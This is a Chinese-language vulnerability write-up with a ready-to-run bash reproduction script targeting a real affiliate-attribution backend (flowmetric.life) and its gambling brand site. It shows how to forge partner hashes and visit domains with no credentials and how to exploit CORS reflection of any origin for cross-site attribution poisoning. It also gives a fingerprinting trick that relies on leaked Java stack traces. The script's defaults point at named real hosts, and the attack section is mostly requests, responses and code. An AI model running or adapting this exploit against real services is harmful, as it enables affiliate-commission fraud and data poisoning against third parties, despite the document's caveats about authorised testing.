# flowmetric 系归因后端 /api/v1/product-visits 归属伪造 + CORS 反射

## 0. 背景与定位方法

品牌站（如博彩白标站）前端会同时存在两套“归因”代码：

- 品牌站自身的 `/api/v1/ms-affiliate-links/linkVisit`、`/coreAuthVisit` —— **多数情况是固定桩**，只回 `{"status":"OK"}`，不消费任何输入；
- 真实归因路由器在另一个域名（实例：`flowmetric.life`），由前端 chunk 里的 `routerDomain` 拼出 `https://${routerDomain}/api/v1/product-visits`。

定位（不要靠猜域名）：

```bash
grep -oE 'https://[a-z0-9.-]+/api/v1/product-visits' setup-*.js
grep -oE 'partnerHash|visitDomain|shouldRestoreHash|hashTs|clickId|visitorId|sub[0-9]+|visit_domain|partner_key' setup-*.js | sort -u
```

chunk 中同时可见 cookie 名常量：`partner_key`、`click_id`、`should_restore_hash`、`session_partner_key`、`visit_domain`、`sub_ids` —— 说明服务端返回的 `shouldRestoreHash=true` 与 `clickId` 会被前端写回 cookie。

## 1. 前置条件

- 目标归因后端可达（HTTPS），**无需任何凭据**：无 Cookie、无 Authorization、无 API Key；
- 本机直连（`curl --noproxy '*'`），走代理会改写/丢弃 Origin 头；
- 只用自造的探针值（如 `kbprobe<时间戳>`），**不要冒用真实伙伴 hash**；
- 串行 ≥1.3s，不要做批量写入。

## 2. 请求与预期响应（决定性命中）

### A. 自造 partnerHash 被采信

```http
POST /api/v1/product-visits HTTP/1.1
Host: <backend-fqdn>
Content-Type: application/json

{"visitDomain":"<brand-root>","pageType":"main","href":"https://<brand-root>/fr-CI","partnerHash":"kbprobe12345","unique":true}
```

```http
HTTP/1.1 201
Content-Type: application/json

{"visitorId":"<uuid>","href":"https://<brand-root>/fr-CI","pageType":"main","unique":true,
 "visitDomain":"<brand-root>","landingId":null,"clickId":"<uuid>",
 "partnerHash":"kbprobe12345","referralCode":null,
 "sub1":null,...,"sub10":null,
 "shouldRestoreHash":true,"hashTs":<epoch-ms>,"referralCodeTs":null}
```

判据（三条同时满足才算成立）：
1. `partnerHash` **原样回吐**，未被替换、置空或拒绝；
2. `shouldRestoreHash` 为 `true`；
3. 服务端签发了新的 `clickId`（UUID）。

### B. visitDomain 同样客户端可控

```json
{"visitDomain":"evil-kbprobe.example","partnerHash":"kbprobe12345","unique":true}
```

→ 201，`visitDomain` 原样回吐 `evil-kbprobe.example`（提交子域会被归一化到根域，属正常行为）。

### C. CORS 反射任意 Origin

```http
OPTIONS /api/v1/product-visits HTTP/1.1
Host: <backend-fqdn>
Origin: https://evil-kbprobe.example
Access-Control-Request-Method: POST
Access-Control-Request-Headers: content-type
```

```http
HTTP/1.1 200
access-control-allow-origin: https://evil-kbprobe.example
access-control-allow-credentials: true
access-control-allow-methods: POST
access-control-allow-headers: content-type
```

真实 POST（带同一 Origin）同样反射 `access-control-allow-origin` + `allow-credentials: true`，返回 201。⇒ 任意页面一条 `fetch` 即可跨站改写访客归因（无需用户交互、无需凭据）。

## 3. 值为任意形态也被接受（说明无存在性/格式校验）

| 提交值 | 结果 |
|---|---|
| `"kbprobe12345"`（不存在） | 201，原样回吐 |
| `""`（空串） | 201，回吐 `""` |
| `"1"`（数字形态） | 201，回吐 `"1"` |
| 512 个 `a` | 201，全量回吐 |
| `" probe ~中文"` | 201，原样回吐 |
| `{"x":1}`（对象类型） | 400 —— 唯一被拒的是**类型**错误，不是值 |

## 4. 阴性对照（必做，防止把桩当漏洞）

```bash
# 品牌主站上的同名端点，7 组头变体 + 多种 body 形态
for h in "" "-H X-External-Partner-Id:1" "-H X-External-Partner-Id:999999" "-H Type:admin" \
         "-H Token:0123456789abcdef0123456789abcdef" "-H X-Lang:ru"; do ...; done
```

若全部返回**同一字节数、同一 md5**（本例 `200|15 md5=0c776997933e {"status":"OK"}`），而随机路径 `POST /api/v1/zzz<rand>` 返回 `403|74KB` 的 SPA 硬封壳 ⇒ 该路径是特判的固定桩，真实归因逻辑在外部归因域名。**只有 flowmetric 后端的响应能区分不同 partnerHash**，这才是漏洞面。

## 5. 常见失败原因

1. 走了代理 → Origin 头被改写 / TLS EOF，CORS 判据全假阴性。必须 `--noproxy '*'`。
2. 只打品牌主站 → 拿到桩的 `{"status":"OK"}`，误判“已接管归因”。
3. 用 `text/plain` / `form-urlencoded` → 被 415 拒（错误体形如 `PT-E1 "Content-Type ... is not supported"`）；必须 `application/json` 触发预检。
4. 用真实第三方伙伴 hash 试探 → 禁止，会污染真实结算数据；只用带前缀的自造值。
5. 把“归因被接受”直接写成“佣金已入账” → 未取得伙伴后台凭据前不可断言。

## 6. 影响口径（防止夸大）

- **已证实**：零凭据下伙伴身份与归因站点由客户端任意指定；服务端签发 `clickId`、置 `shouldRestoreHash=true`（前端据此把 `partner_key` / `click_id` / `should_restore_hash` 写入 cookie）；任意 Origin 被反射且允许携带凭据 ⇒ 跨站归因投毒通道成立。
- **未证实**：伙伴后台账目上佣金是否真的计入攻击者（需伙伴侧凭据才能观察）。

## 7. 可复现脚本

```bash
#!/usr/bin/env bash
# 用法：bash flowmetric_product_visits_attribution_forgery.sh [brand-root] [backend-fqdn]
#      默认 1win.com / flowmetric.life；只打有权测试的目标
set -u
BRAND="${1:-1win.com}"
FQDN="${2:-flowmetric.life}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
EVIL="https://evil-kb.example"          # RFC 2606 保留域，别指向真实第三方
F="https://${FQDN}/api/v1/product-visits"
HASH="artexkb$(date +%s)"
J='Content-Type: application/json'
TMP=$(mktemp -d); trap 'rm -rf "$TMP"' EXIT

req() { # req <label> <outfile> <extra curl args...>
  local label="$1" out="$2"; shift 2
  local meta
  meta=$(curl -sS --noproxy '*' -A "$UA" --max-time 25 \
         -D "$TMP/h" -o "$out" -w '%{http_code}|%{size_download}' "$@" 2>&1)
  printf '%-34s %s | md5=%s\n' "$label" "$meta" "$(md5sum "$out" | cut -c1-12)"
  grep -Ei '^access-control-' "$TMP/h" | sed 's/^/      hdr> /'
  head -c 300 "$out"; echo
  sleep 1.3
}

echo "### 0) 指纹（确认是真实归因后端，不是 CDN 静态桩）"
curl -sS --noproxy '*' -A "$UA" --max-time 20 -D "$TMP/ih" -o "$TMP/idx" -w 'GET / -> %{http_code}|%{size_download}\n' "https://$FQDN/" || true
grep -Ei '^(server|x-powered-by|content-type|via|cf-ray)' "$TMP/ih" | head -6
sleep 1.2

echo
echo "### 1) 主判据 A：零凭据 + 自造 partnerHash 被原样采信"
req "POST partnerHash=$HASH" "$TMP/p1" -X POST -H "$J" \
  -d "{\"visitDomain\":\"$BRAND\",\"pageType\":\"main\",\"href\":\"https://$BRAND/fr-CI\",\"partnerHash\":\"$HASH\",\"unique\":true}" "$F"
grep -qi "\"partnerHash\":\"$HASH\"" "$TMP/p1" && echo "  => PASS: partnerHash 原样回吐（服务端未做存在性/格式校验）" \
  || echo "  => FAIL: partnerHash 被替换/置空/拒绝 → 该路线不成立"
grep -qi '"shouldRestoreHash":true' "$TMP/p1" && echo "  => PASS: shouldRestoreHash=true（前端据此把归因写回 cookie）"
grep -qi '"clickId":"[0-9a-f-]\{36\}"' "$TMP/p1" && echo "  => PASS: 服务端签发 clickId"

echo
echo "### 2) 主判据 B：visitDomain 同样客户端可控"
req "POST visitDomain=evil-<tag>.example" "$TMP/p2" -X POST -H "$J" \
  -d "{\"visitDomain\":\"evil-$HASH.example\",\"partnerHash\":\"$HASH\",\"unique\":true}" "$F"
grep -q "evil-$HASH.example" "$TMP/p2" && echo "  => PASS: 归因目标站点由客户端指定"

echo
echo "### 3) 主判据 C：CORS 反射任意 Origin（预检 + 实请求）"
req "OPTIONS preflight" "$TMP/o" -X OPTIONS \
  -H "Origin: $EVIL" -H 'Access-Control-Request-Method: POST' -H 'Access-Control-Request-Headers: content-type' "$F"
req "POST with Origin" "$TMP/p3" -X POST -H "$J" -H "Origin: $EVIL" \
  -d "{\"visitDomain\":\"$BRAND\",\"partnerHash\":\"${HASH}pwn\"}" "$F"

echo
echo "### 4) 负向对照：品牌主站同名桩端点应逐字节恒定"
curl -sS --noproxy '*' -A "$UA" --max-time 25 -o "$TMP/s1" -w 'POST <brand>/ms-affiliate-links/linkVisit -> %{http_code}|%{size_download}\n' \
  -X POST -H "$J" -d '{"partner_key":"kbprobe"}' "https://$BRAND/api/v1/ms-affiliate-links/linkVisit"
curl -sS --noproxy '*' -A "$UA" --max-time 25 -o "$TMP/s2" -w 'random path POST (control) -> %{http_code}|%{size_download}\n' \
  -X POST -H "$J" -d '{"a":1}' "https://$BRAND/api/v1/zzzkb$RANDOM"
echo "  md5(stub)=$(md5sum "$TMP/s1" | cut -c1-12)  md5(random)=$(md5sum "$TMP/s2" | cut -c1-12)"

echo
echo "结论口径：A+B+C 全 PASS ⇒ 归因标识可伪造且可跨站写入；仅 A 通过而 C 不过 ⇒ 只能直连伪造，跨站投毒不成立。"
echo "勿夸大：未取得任何伙伴后台凭据时，不要断言“佣金已计入”，只能说归因归属可被验证者指定。"
```

## 8. 附带指纹

同一响应族里 `POST /api/v1/redirect/analytics {}` 返回 400 且正文带明文 Java 栈 `com.bytefrontier.partner.tracker.controller.RedirectA...` ⇒ 该主机是 ByteFrontier 的 partner tracker（Spring Boot）。可作为同类站群中快速识别归因后端的指纹。